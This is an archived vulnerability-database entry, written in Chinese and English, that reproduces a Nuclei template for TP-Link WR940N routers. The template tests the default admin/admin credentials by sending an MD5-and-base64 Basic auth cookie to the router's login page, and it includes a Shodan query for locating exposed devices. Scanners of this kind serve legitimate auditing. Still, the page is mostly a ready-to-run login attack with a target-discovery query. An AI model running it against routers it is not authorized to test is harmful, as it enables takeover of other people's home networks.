---
title: 'tplink-wR940n-default-login: TP-Link Wireless N Router WR940N - Default-Login'
cve: ''
severity: 高危
type: ''
vendor: tp-link
product: tplink-wR940n-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tplink/tplink-wR940n-default-login.yaml
biupoc_url: https://poc.biu.life/ti/P2KopNOt9W3e86czplVZsBlFbIfbJVnw077VrDa5j3ZnzIKr6A2OxuIrQ1fMZvStlfH-LZuI58nmFuLBZ2dVVPjj413BRiRnpXKN6nzL75Ruuld277xqZIXJWg
references:
- https://www.tp-link.com/us/user-guides/TL-WR940N_V6/chapter-3-login
- https://www.tp-link.com/us/user-guides/TL-WR940N_V6/faq
- https://www.tp-link.com/us/support/faq/87/
- https://router-network.com/tp-link/tl-wr940n-v3-x
- https://modemly.com/TP-Link-TL-WR940N-router-setup
- https://www.cleancss.com/router-default/TP-LINK/TL-WR940N
- https://www.routerdefaults.org/tp-link/tl-wr940n
- https://portforward.com/tp-link/passwords/
- https://emulator.tp-link.com/EMULATOR_wr940nv5_us_AP_new/userRpm/Index.htm
- https://static.tp-link.com/res/down/doc/TL-WR940N_V3_UG.pdf
---

# tplink-wR940n-default-login: TP-Link Wireless N Router WR940N - Default-Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/P2KopNOt9W3e86czplVZsBlFbIfbJVnw077VrDa5j3ZnzIKr6A2OxuIrQ1fMZvStlfH-LZuI58nmFuLBZ2dVVPjj413BRiRnpXKN6nzL75Ruuld277xqZIXJWg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：tplink-wR940n-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: tplink-wR940n-default-login

info:
  name: TP-Link Wireless N Router WR940N - Default-Login
  author: ritikchaddha
  severity: high
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"/userRpm/"
  tags: tplink,wR940n,default-login,misconfig,vuln

variables:
  username: "admin"
  password: "admin"
  en_pass: "{{md5(password)}}"
  cookie: "{{base64(username + ':' + en_pass)}}"

http:
  - raw:
      - |
        GET /userRpm/LoginRpm.htm?Save=Save HTTP/1.1
        Host: {{Hostname}}
        Cookie: JS=true; Authorization=Basic {{cookie}}

    host-redirects: true
    max-redirects: 2
    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - 'location\.href(.*)\/([A-Z]+)\/userRpm\/Index\.htm";'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        part: header
        status:
          - 200
# digest: 4a0a00473045022100d76e9029aabe95c73fff0d3356155067df232a0bf9b0f1b808472121bfa69b2f0220654d92f9d3bd4b62389f0f474ed363c1f9c6060636c121f5fb989451345dbd55:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tplink-wr940n-default-login-tp-link-wireless-n-router-wr940n-default-login.yaml`](../../pocs/2025/2025_tplink-wr940n-default-login-tp-link-wireless-n-router-wr940n-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tplink/tplink-wR940n-default-login.yaml
- https://www.tp-link.com/us/user-guides/TL-WR940N_V6/chapter-3-login
- https://www.tp-link.com/us/user-guides/TL-WR940N_V6/faq
- https://www.tp-link.com/us/support/faq/87/
- https://router-network.com/tp-link/tl-wr940n-v3-x
- https://modemly.com/TP-Link-TL-WR940N-router-setup
- https://www.cleancss.com/router-default/TP-LINK/TL-WR940N
- https://www.routerdefaults.org/tp-link/tl-wr940n
- https://portforward.com/tp-link/passwords/
- https://emulator.tp-link.com/EMULATOR_wr940nv5_us_AP_new/userRpm/Index.htm
- https://static.tp-link.com/res/down/doc/TL-WR940N_V3_UG.pdf
